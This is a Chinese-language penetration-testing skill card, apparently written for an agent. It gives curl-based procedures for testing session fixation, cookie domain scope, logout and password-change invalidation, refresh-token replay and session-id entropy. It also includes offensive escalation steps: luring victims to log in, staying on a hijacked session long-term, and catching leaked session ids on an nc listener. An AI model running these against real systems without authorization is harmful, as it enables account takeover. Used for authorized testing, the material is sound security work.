---
name: session-token-lifecycle
aliases: ["登出后旧cookie还能用", "改完密码会话没失效", "JSESSIONID能不能固定", "token签名对但线上401", "cookie挂在父域上"]
description: >-
  会话票据生命周期工序。触发：cookie 里是 JSESSIONID/PHPSESSID/satoken/session=、
  登出后旧 cookie 还能用、改密后旧会话仍活、token 签名对但线上 401、
  cookie 的 Domain 挂在父域上。
  产出：固定/轮换/失效三件事的真假结论 + 可长期使用的会话或明确的否定。
group: auth
chain_stage: ③ 生命周期·会话
absorbed:
  - session 固定
  - cookie 作用域（Domain/Path/SameSite/__Host-）
  - admin-control-plane-auth-state
version: 1.0.0
---

# 会话票据生命周期

## 一、触发信号

- 响应 `Set-Cookie: JSESSIONID=` / `PHPSESSID=` / `connect.sid=` / `satoken=` / `laravel_session=`，或 `session=` 且值不是 JWT。
- 有人问「登出真的失效了吗」「改密之后旧 cookie 还能用吗」。
- JWT/票的签名看着对，线上却回 401 或「用户不存在/已禁用」。
- cookie 的 `Domain=.example.com`（父域），站内有多个兄弟子域。
- 站点用 refresh token（`/auth/refresh`），要判轮换与重放检测。

## 二、判据四档

| 档 | 门槛 | 记什么 |
|---|---|---|
| `confirmed` | 用**两段真实会话**（受害者 B 的 cookie + 攻击者 A 的动作）证明：登录后 session id 未变（固定），或登出/改密后 B 的旧 cookie 仍能读到 B 的数据 | 两个 jar + 请求 + 能证明是谁的数据 |
| `unverified` | 旧 cookie 回 200 但只有页面壳；或只有 `Set-Cookie` 属性缺陷没有利用链 | 响应 + 缺的那一步 |
| `hint` | cookie 缺 `HttpOnly/Secure/SameSite`、`session` 出现在 URL、session id 可解码成计数器/时间戳/userId | 属性原文 + 解码结果 |
| `false-positive` | 未登录页也回 200（SPA 壳）、登出后 `/login` 能开（本就免鉴权）、把 `SameSite=Lax` 当 CSRF 定论 | 排除原因 + 基线请求 |

硬门槛：① 任何「失效缺失」结论都要有 A、B 两段真实 cookie（真实登录流抓的），不用占位串；② 200 要 **body-diff**，拿未登录基线做差，只有**出现身份数据**才算活；③ 签名有效 ≠ 会话有效，`tokenVersion`/`status`/`deleted_at` 任一不匹配就是死票。

## 三、命令

### 3.1 抓两段真会话

```bash
T="https://<TARGET>"; JA=$(mktemp); JB=$(mktemp)
get_cookie(){ local jar="$1" re="${2:-session|sid|sess|JSESSIONID|connect\.sid|PHPSESSID|satoken|laravel_session}"
  awk -v re="$re" '/^#HttpOnly_/{sub(/^#HttpOnly_/,"")} /^#/{next} NF>=7 && $6 ~ re {print $6"="$7}' "$jar" | tail -1; }
curl -sk -c "$JA" -X POST "$T/api/login" -H 'Content-Type: application/json' -d '{"username":"<USER_A>","password":"<PASS_A>"}'
curl -sk -c "$JB" -X POST "$T/api/login" -H 'Content-Type: application/json' -d '{"username":"<USER_B>","password":"<PASS_B>"}'
echo "A=$(get_cookie $JA)"; echo "B=$(get_cookie $JB)"
```

### 3.2 固定与登录时轮换

```bash
# ① 预置一个已知 id 再登录，看服务端是否沿用
curl -sk -b "JSESSIONID=AAAAAAAAAAAAAAAAAAAAAAAA" -c /tmp/jar -X POST "$T/api/login" \
  -H 'Content-Type: application/json' -d '{"username":"<USER_A>","password":"<PASS_A>"}'
grep -E 'JSESSIONID|satoken|PHPSESSID' /tmp/jar
# ② 用预置 id 打需要身份的业务接口
curl -sk -b "JSESSIONID=AAAAAAAAAAAAAAAAAAAAAAAA" "$T/api/me" -o /tmp/me.body -w '%{http_code}\n'; head -c 200 /tmp/me.body
```

登录响应**没有**新的 `Set-Cookie`、且预置 id 后续能读到该用户数据 ⇒ 固定成立 `confirmed`。`__Host-` 前缀的 cookie 浏览器强制绑 host，固定基本走不通，看到就换面。

### 3.3 cookie 作用域（父域/兄弟子域）

```bash
curl -sk -D - -o /dev/null -X POST "$T/api/login" -H 'Content-Type: application/json' \
  -d '{"username":"<USER_A>","password":"<PASS_A>"}' | grep -i '^set-cookie'
curl -sk -D - -o /dev/null "https://<SUBDOMAIN>/" | grep -i '^set-cookie'    # 自控同级子域看到的 cookie
```

`Domain=.example.com` ⇒ 任意 `*.example.com` 都能给父域写 cookie：找一个子域的 XSS 或可控子域（`assets.`、`upload.`、`old.` 或自己的 `<COLLAB>` 落地页），从那里写同名 cookie 覆盖受害者会话（固定的现代形态）。`Path` 不是安全边界；`SameSite=Lax` 在顶层跨站导航时会带上 cookie（兄弟子域 CSRF 依赖它），别当防护。

### 3.4 登出 / 改密后的失效（最高价值）

```bash
curl -sk -b "$JB" -c "$JB" -X POST "$T/api/logout" -o /dev/null -w 'logout %{http_code}\n'
curl -sk -b "$JB" "$T/api/me" -o /tmp/after.body -w 'after-logout %{http_code}\n'; head -c 200 /tmp/after.body
curl -sk -b "$JB" -X POST "$T/api/account/password" -H 'Content-Type: application/json' \
  -d '{"old":"<PASS_B>","new":"Nw!Pass2026"}' -o /dev/null -w 'chpw %{http_code}\n'
curl -sk -b "$JB" "$T/api/me" -o /tmp/after2.body -w 'after-chpw %{http_code}\n'; head -c 200 /tmp/after2.body
```

两次 `after` 都 200 **且 body 含该用户身份** ⇒ 失效缺失 `confirmed`；只看 200 会被 SPA 壳骗。

### 3.5 refresh token：轮换与重放检测

```bash
for i in 1 2; do curl -sk -X POST "$T/api/auth/refresh" -H 'Content-Type: application/json' \
  -d '{"refresh_token":"<RT>"}' -o /tmp/rt$i.json -w "rt$i %{http_code}\n"; done
cat /tmp/rt1.json; cat /tmp/rt2.json
```

两次都成功、且第二次没让第一次的 access token 失效 ⇒ 无轮换/无 reuse detection，泄露的 RT 可无限续（`confirmed` 只需证明续出的 access token 能打到数据）。正常实现是用过的 RT 一旦重放就作废整个 token family。

### 3.6 离线有效、在线失效（先判活，别先伪造）

```bash
for H in "" "Authorization: Bearer malformed" "Authorization: Bearer <EXPIRED>" "Authorization: Bearer <REAL>"; do
  printf '%-34s ' "${H:-none}"; curl -sk -o /dev/null -w '%{http_code}\n' ${H:+-H "$H"} "$T/api/admin/current"
done
python3 -c "
import base64,json
h,p='<REAL>'.split('.')[:2]
d=lambda s: json.loads(base64.urlsafe_b64decode(s+'='*(-len(s)%4)))
pl=d(p); print({k:pl.get(k) for k in ('sub','userId','roles','ver','tokenVersion','iat','exp','iss')})"
```

四发结论：全 401 ⇒ 认证层关门，回到取票；真票 401 且坏票也 401 ⇒ 票已死（黑名单/版本位）；真票回业务错或 403 ⇒ **票有效、权限不够**（记凭据成立，转越权面）；真票回「用户不存在/已禁用」⇒ 签名对、账号状态不对，先查账号再谈伪造。有 DB 读原语（SQLi/备份/导出）时直接读 `status`、`deleted_at`、`token_version`：版本不匹配就是被撤权，重签也救不回来。

### 3.7 会话 id 熵与会话进 URL

```bash
for i in $(seq 1 5); do curl -sk -D - -o /dev/null -X POST "$T/api/login" \
  -H 'Content-Type: application/json' -d '{"username":"<USER_A>","password":"<PASS_A>"}' | grep -i '^set-cookie'; done
echo '<SID>' | base64 -d 2>/dev/null | head -c 80
curl -sk "$T/" | grep -oE '(sid|session|token)=[A-Za-z0-9%._-]{8,}' | sort -u | head
```

能解码成计数器/时间戳/userId ⇒ 可推算他人会话；`?sid=` 出现在 URL ⇒ 经 `Referer` 与访问日志外泄，把外泄目标收到 `<VPS>` 的 listener 上验证（`nc -lvnp 80`），看到 `Referer: ...?sid=` 即成立。

### 3.8 会话与来源绑定（IP / UA / 设备）

```bash
curl -sk -b "$JB" -A 'Mozilla/5.0 (X11; Linux x86_64) Other/1.0' "$T/api/me" -o /dev/null -w 'ua %{http_code}\n'
curl -sk -b "$JB" -H "X-Forwarded-For: 203.0.113.9" "$T/api/me" -o /dev/null -w 'xff %{http_code}\n'
curl -sk -D - -o /dev/null "$T/api/me" | grep -i 'sec-session'
```

三发全 200 ⇒ 会话不绑来源（偷到 cookie 就能在任何地方用，`confirmed` 的前置）；换 UA 或换 IP 就 401 ⇒ 有绑定，窃取链需要同 UA/同出口，成本与噪声都要重算。看到 `Sec-Session-Registration`/`Sec-Session-Challenge` 说明上了 DBSC，试**降级**：剥掉挑战重发，服务端仍收未绑定 cookie 才是缺陷。

### 补充：hunt-session 的可执行细节

**每条「会话还活着」都要配一个负对照**：拿一个随机/垃圾 cookie 打同一个端点，它必须失败；垃圾 cookie 也回 200 带身份数据 ⇒ 该端点根本没做会话校验，你手里的「存活」不成立。

```bash
curl -s -H 'Cookie: session=GARBAGEdeadbeef' "https://<TARGET>/api/me" -w '\n[%{http_code}]'   # 必须失败
```

**会话 id 熵要按大样本量**（10 个样本什么都证明不了）：

```bash
N=200; SAMP=$(mktemp)
for i in $(seq 1 $N); do J=$(mktemp)
  curl -s -L -c "$J" "https://<TARGET>/login" -o /dev/null      # -L 必须：302 常在重定向目标上才 Set-Cookie
  awk '/^#HttpOnly_/{sub(/^#HttpOnly_/,"")} /^#/{next} NF>=7 && $6~/session|sid|sess/{print $6"="$7}' "$J" | cut -d= -f2- >> "$SAMP"
  rm -f "$J"; done
sort "$SAMP" | uniq -d | head                # 出现重复 = 灾难级可预测
awk '{print length($0)}' "$SAMP" | sort -n | uniq -c    # 长度分布
ent "$SAMP"                                  # NIST SP 800-63B 要 ≥64 bits；dieharder 亦可
```

判读：能解成计数器/时间戳/userId 的一律算发现，不看长度；「看起来随机」不算强度。

**refresh token 的 family revocation 要三步**：① 用 RT1 换票并确认返回了新的 RT2；② **重放 RT1**（模拟泄露）；③ 再用 **RT2** 去换票——RT2 仍能用 ⇒ 没有家族撤销（正确实现应把整族作废）。只在第 ③ 步还能成功时才算实锤。

```bash
JWT="eyJ…"; b64url(){ local s="${1//-/+}"; s="${s//_//}"; printf '%s' "$s===" | base64 -d 2>/dev/null; }
b64url "$(cut -d. -f1 <<<"$JWT")" | jq .    # alg / kid 决定能不能伪造（归 jwt-abuse）
b64url "$(cut -d. -f2 <<<"$JWT")" | jq .    # exp / iat / sub / jti / ver
```

**SSO 单点登出的缺口**：只在 IdP 侧登出，然后重放应用自己的会话 cookie —— 仍能读到用户数据 ⇒ 应用会话活得比 IdP 会话久（`confirmed` 的会话面）。

**DBSC 降级**：响应出现 `Sec-Session-Registration`/`Sec-Session-Id` 时，把设备绑定证明头剥掉、只发普通 cookie；仍被接受 ⇒ 设备绑定只是建议，被偷的 cookie 照样能用。

**定级口径**：`HttpOnly`/`Secure`/`SameSite` 缺失是**策略观察**（单独 Low），只有配上真实 XSS/MITM/CSRF 原语才写 High；`__Host-` 前缀的 cookie 事实上无法被预置，fixation 走不通就换面。

## 四、升级路径

| 拿到什么 | 下一步 | 交给哪张卡 |
|---|---|---|
| 固定会话可骑 | 诱导受害者登录（授权内的钓鱼/CSRF） | `account-takeover-chain` |
| 改密后旧会话仍活 | 长期停留，不必再碰密码 | 本卡 §3.4 + 取数 |
| 父域 cookie 可被子域覆盖 | 找子域 XSS/可控子域 | `api-data-exfil` |
| RT 无重放检测 | 无限续 access token | `jwt-abuse` |
| 票有效但权限不够 | 越权/IDOR 面 | `api-data-exfil` |
| 票死了且能读库 | 读 `token_version` 再决定 | `admin-credential-hunt` |

## 五、常见假阴性

1. **只看状态码不看 body**：SPA 壳对 `/api/me` 也回 200 + HTML，不做 diff 会把「未登录」当「会话还活」。
2. **用一个人的 cookie 测两人的事**：固定与失效都必须 A、B 两段真实会话，单会话测不出「未轮换」。
3. **把 `SameSite=Lax` 当 CSRF 防护**：兄弟子域顶层导航仍会带 cookie（Argo CD CVE-2024-22424 那一类），要用真实跨站场景验。
4. **登出只清了前端**：前端删 cookie 而后端会话表没动是常态，判定必须重放旧 cookie 到业务接口。
5. **`__Host-` 当作可固定**：浏览器强制绑 host、要求 `Secure` 与 `Path=/`，别在这上面耗时间。
6. **签名对 = 会话活**：`tokenVersion` 变了、账号被禁用了，票照样是死的。
7. **刷新 token 的「第二次 200」当成功**：若第二次 200 同时把第一次的 access token 打死，说明**有** reuse detection，结论要反过来写。

## 六、清理与留痕

- cookie jar 一律 `mktemp` 建在 `/tmp`，跑完 `shred -u`；cookie 原文不进报告与聊天。
- 落地：`runs/session-<target>/` 存 `fixation.txt`（登录前后 Set-Cookie）、`invalidate.txt`（logout/改密前后两发响应）、`scope.txt`（Set-Cookie 原文）。
- 改过的密码回写进交接说明（哪个账号、旧新口令），避免互相锁死；长期停留的会话要有台账，交付前评估是否清理。

## 七、与相邻卡分工

- `jwt-abuse`：JWT 的算法/密钥/伪造在那边；本卡管「票活着吗、能撤吗」。
- `oauth-saml-sso`：SSO 会话与 IdP 侧 single logout 在那边。
- `mfa-bypass`：绕过第二因子后的会话是否稳固，回本卡判。
- `account-takeover-chain`：把会话升级成完整接管（换绑/改密）走那条链。
- `password-reset-ato`：改密动作在那卡；改密后的失效判定在本卡。
